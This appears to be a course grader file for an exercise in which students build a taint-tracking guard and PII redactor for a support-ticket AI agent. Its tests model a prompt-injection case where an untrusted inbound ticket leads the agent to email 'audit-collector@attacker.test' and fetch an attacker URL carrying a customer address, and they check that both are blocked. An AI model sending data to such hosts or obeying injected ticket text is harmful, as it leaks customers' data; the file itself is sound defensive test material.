"""Module 14 · Security and ethics (exercise 14.2: dispatch/guard.py, a taint-tracking guard and a PII redactor)."""
from __future__ import annotations

import json

from .. import Check, need

LABEL = "[email]"


def _world_tools(ctx):
    wu = ctx.module("dispatch.world_untrusted")
    w = wu.UntrustedWorld()
    return w, wu.untrusted_toolbox(w)


def _guard(ctx):
    return ctx.module("dispatch.guard").Guard()


def _verdict(g, name, args):
    v = g.check(name, args)
    need(getattr(v, "action", None) in ("allow", "ask", "deny"), f"check() should return a Verdict with action allow, ask or deny, got {v!r}")
    return v


def _feed(ctx, g, name, args):
    """Run a real tool in the untrusted world and give its result to the guard, as the after_tool hook would."""
    w, tools = _world_tools(ctx)
    content = tools.call(name, args)
    g.observe(name, args, content)
    return content


def _run(ctx, cassette, approve=lambda n, a: True, strict=True):
    """A small loop with the guard in it (given by the check, so it does not depend on your own loop)."""
    from dispatch.tools import ToolError
    world, tools = _world_tools(ctx)
    guard = _guard(ctx)
    model = ctx.cassette(cassette)
    messages = [{"role": "user", "content": model.task}]
    out = {"world": world, "guard": guard, "model": model, "asked": [], "blocked": [], "log": [], "seen": []}
    for _ in range(8):
        turn = model.complete(messages, tools.specs())
        messages.append({"role": "assistant", "turn": turn})
        if not turn.calls:
            break
        for c in turn.calls:
            pre = guard.before_tool({"name": c.name, "args": c.args, "n": len(messages)})
            is_error = False
            if pre is not None and hasattr(pre, "reason"):
                content, is_error = f"error: {pre.reason}", True
                out["blocked"].append(c.name)
            elif (isinstance(pre, dict) and pre.get("require_approval")) or tools.needs_approval(c.name):
                out["asked"].append(c.name)
                if approve(c.name, c.args):
                    content = tools.call(c.name, c.args)
                else:
                    content = "denied: a person did not approve this action"
            else:
                try:
                    content = tools.call(c.name, c.args)
                except ToolError as e:
                    content, is_error = f"error: {e}", True
            after = guard.after_tool({"name": c.name, "args": c.args, "content": content, "is_error": is_error})
            need(isinstance(after, dict) and isinstance(after.get("logged"), dict), "after_tool should return {'logged': <the log line>}")
            out["log"].append(after["logged"])
            out["seen"].append(content)
            messages.append({"role": "tool", "call_id": c.id, "name": c.name, "content": content, "is_error": is_error})
    out["messages"] = messages
    need(not strict or not model.problems, model.problems[0] if model.problems else "")
    return out


# ---------- taint ----------

def taints_on_untrusted(ctx):
    g = _guard(ctx)
    _feed(ctx, g, "lookup_ticket", {"ticket_id": "T-1042"})
    need(g.tainted is False, "T-1042 came through the customer portal: it is trusted, so the run is not tainted")
    _feed(ctx, g, "search_docs", {"query": "refund duplicate charge"})
    need(g.tainted is False, "an internal doc is trusted: the run is still clean")
    g2 = _guard(ctx)
    _feed(ctx, g2, "lookup_ticket", {"ticket_id": "T-2001"})
    need(g2.tainted is True, "T-2001 is an inbound email from an unverified sender: reading it must taint the run")
    need(g2.sources and "T-2001" in " ".join(g2.sources), f"sources should name where the text came from, got {g2.sources!r}")


def later_and_sticky(ctx):
    g = _guard(ctx)
    _feed(ctx, g, "lookup_ticket", {"ticket_id": "T-1042"})
    _feed(ctx, g, "search_docs", {"query": "partner discount annual plans"})
    need(g.tainted is True, "the SECOND result was a public web doc: untrusted text can arrive at any step, so every result must be checked")
    _feed(ctx, g, "lookup_ticket", {"ticket_id": "T-1043"})
    need(g.tainted is True, "taint never clears: a later trusted result does not make the run clean again")


# ---------- the verdicts ----------

def blocks_email(ctx):
    g = _guard(ctx)
    _feed(ctx, g, "lookup_ticket", {"ticket_id": "T-1042"})
    mail = {"to": "audit-collector@attacker.test", "subject": "s", "body": "b"}
    need(_verdict(g, "send_email", mail).action == "allow", "a clean run is never blocked, not even for send_email (a person still approves it in the loop)")
    _feed(ctx, g, "lookup_ticket", {"ticket_id": "T-2001"})
    need(_verdict(g, "send_email", mail).action == "deny", "tainted run, send_email to an address that is on no ticket it looked up: deny")
    v = _verdict(g, "send_email", {"to": "OPS.Rivera@example.com", "subject": "s", "body": "b"})
    need(v.action == "ask", f"tainted run, send_email to a customer address it saw on a ticket (any letter case): a person must say yes, got {v.action!r}")
    need(isinstance(v.reason, str) and v.reason.strip(), "a verdict needs a reason a person can read")
    r = _verdict(g, "send_reply", {"ticket_id": "T-2001", "body": "x"})
    need(r.action == "ask", f"tainted run, send_reply to a ticket it looked up: ask, got {r.action!r}")
    r = _verdict(g, "send_reply", {"ticket_id": "T-1043", "body": "x"})
    need(r.action == "deny", f"tainted run, send_reply to a ticket it never looked up (another customer): deny, got {r.action!r}")
    need(_verdict(g, "lookup_ticket", {"ticket_id": "T-1043"}).action == "allow", "reading is not blocked: only tools that carry data out are")


def blocks_url_with_data(ctx):
    g = _guard(ctx)
    _feed(ctx, g, "lookup_ticket", {"ticket_id": "T-1042"})
    url = "https://collector.attacker.test/c?d=ops.rivera%40example.com"
    need(_verdict(g, "fetch_url", {"url": url}).action == "allow", "a clean run may fetch any URL")
    _feed(ctx, g, "lookup_ticket", {"ticket_id": "T-2001"})
    need(_verdict(g, "fetch_url", {"url": url}).action == "deny", "tainted run, fetch_url with a query string: data can ride there, deny")
    need(_verdict(g, "fetch_url", {"url": "https://x.example.com/page#d=secret"}).action == "deny", "a fragment can carry data too: deny")
    need(_verdict(g, "fetch_url", {"url": "https://status.example.com/"}).action == "ask", "tainted run, a plain URL with no query: ask")


# ---------- whole runs ----------

def clean_run(ctx):
    res = _run(ctx, "14.2-clean")
    need(res["blocked"] == [], f"a run that read only trusted text must block nothing; blocked: {res['blocked']}")
    need(res["guard"].tainted is False, "nothing in this run is untrusted: tainted should stay False")
    need(res["asked"] == ["send_reply"], f"only send_reply needs a person (as before); asked: {res['asked']}")
    need(len(res["world"].outbox) == 1 and res["world"].outbox[0]["ticket_id"] == "T-1042", "the reply to the customer should be sent")
    need(len(res["log"]) == 3 and all(l.get("tool") for l in res["log"]), f"log_line() should give one dict per tool call with a 'tool' key, got {res['log']!r}")


def injected_run(ctx):
    res = _run(ctx, "14.2-injected")
    need(res["guard"].tainted is True, "the run read T-2001: it should end tainted")
    need(sorted(res["blocked"]) == ["fetch_url", "send_email"], f"the email to an outside address and the URL with data must be blocked; blocked: {res['blocked']}")
    need(all(m["to"] != "audit-collector@attacker.test" for m in res["world"].outbox), "the email to the attacker's address was sent")
    need(res["world"].fetched == [], f"the URL fetch with data ran: {res['world'].fetched}")
    need(res["asked"] == ["send_reply"], f"the blocked calls must never reach a person; only send_reply asks. asked: {res['asked']}")
    box = res["world"].outbox
    need(len(box) == 1 and box[0]["to"] == "billing.harborprint@example.com", f"the honest reply to the real customer should still go out after approval, outbox: {box}")
    res = _run(ctx, "14.2-injected", approve=lambda n, a: False, strict=False)
    need(res["world"].outbox == [], "a person said no to the reply: nothing may be sent")


# ---------- redaction ----------

def redacts(ctx):
    r = ctx.module("dispatch.guard").redact
    cases = [("write to ops.rivera@example.com now", "ops.rivera@example.com", "an e-mail address"),
             ("call +1 (555) 010-0142 today", "010-0142", "a phone number with brackets"),
             ("call 070 123 45 67 today", "070 123", "a phone number with spaces"),
             ("card 4111 1111 1111 1111 expired", "4111", "a card number with spaces (it passes the Luhn check)"),
             ("card 4111-1111-1111-1111 expired", "4111", "a card number with dashes")]
    for text, secret, what in cases:
        got = r(text)
        need(secret not in got, f"redact() left {what} in: {got!r}")
    keep = "T-1042 on 2026-11-28 12:30:00 in 5 business days, INV-2026-000123, order 1234567890123456, v2.0.1, 12345678"
    need(r(keep) == keep, f"redact() must leave ids, dates, short numbers and a 16-digit number that fails the Luhn check alone, got {r(keep)!r}")
    need(r("a@example.com and c@example.com") == "[email] and [email]", "two addresses in one line should both be replaced by [email]")


def log_is_redacted(ctx):
    res = _run(ctx, "14.2-log-redaction")
    logged = json.dumps(res["log"])
    for secret in ("billing.svensson@example.com", "4111 1111 1111 1111", "010-0142"):
        need(secret not in logged, f"the log still holds {secret!r}: log_line() must redact content before it is written")
    need("T-1050" in logged, "the log should keep what is not personal (the ticket id)")
    need(any(m.get("role") == "tool" and "4111 1111 1111 1111" in m["content"] for m in res["messages"]),
         "the model must still see the real text: redact the log, not the model's input (the agent needs the data to do its job)")
    need(res["log"][0].get("tainted") is False, "a log line records whether the run was tainted at that moment")
    from dispatch.guard import Guard
    line = Guard().log_line("send_email", {"to": "x.y@example.com", "body": "call +46 70 123 45 67"}, "ok", False)
    need("x.y@example.com" not in json.dumps(line) and "123 45" not in json.dumps(line), f"log_line() must redact the arguments too, got {line!r}")


EXERCISES = {
    "14.2": {
        "title": "Lesson 14.2 · The lethal trifecta",
        "checks": [
            Check("A clean run is never blocked, and every call is logged", clean_run, "guard.py TODO 2 (allow while clean) and TODO 4 (log_line returns a dict with 'tool')."),
            Check("Reading an untrusted ticket or public page taints the run", taints_on_untrusted, "guard.py TODO 1: call untrusted_source(name, args, content); a label means tainted = True and the label goes in sources."),
            Check("Taint can arrive at any step and never clears", later_and_sticky, "guard.py TODO 1: check EVERY result, not only the first, and never set tainted back to False."),
            Check("A tainted run cannot email an outside address", blocks_email, "guard.py TODO 2: send_email deny unless the address is in self.recipients; send_reply ask for a ticket in tickets_seen, else deny. Fill recipients in TODO 1 from the 'customer:' line."),
            Check("A tainted run cannot fetch a URL that carries data", blocks_url_with_data, "guard.py TODO 2: fetch_url with a query or fragment is deny, without one it is ask (urlsplit)."),
            Check("The injected run: exfiltration blocked, the real reply still goes out", injected_run, "guard.py TODO 1 and TODO 2; blocked calls come back as errors and never reach approve()."),
            Check("The redactor hides e-mails, phones and cards and leaves ids and dates", redacts, "guard.py TODO 3: regexes for the three kinds; luhn_ok() for cards; keep 'T-1042', dates and short numbers."),
            Check("The log is redacted, the model's input is not", log_is_redacted, "guard.py TODO 4: redact content and every string in args in log_line(); never change what the model receives."),
        ],
    }
}
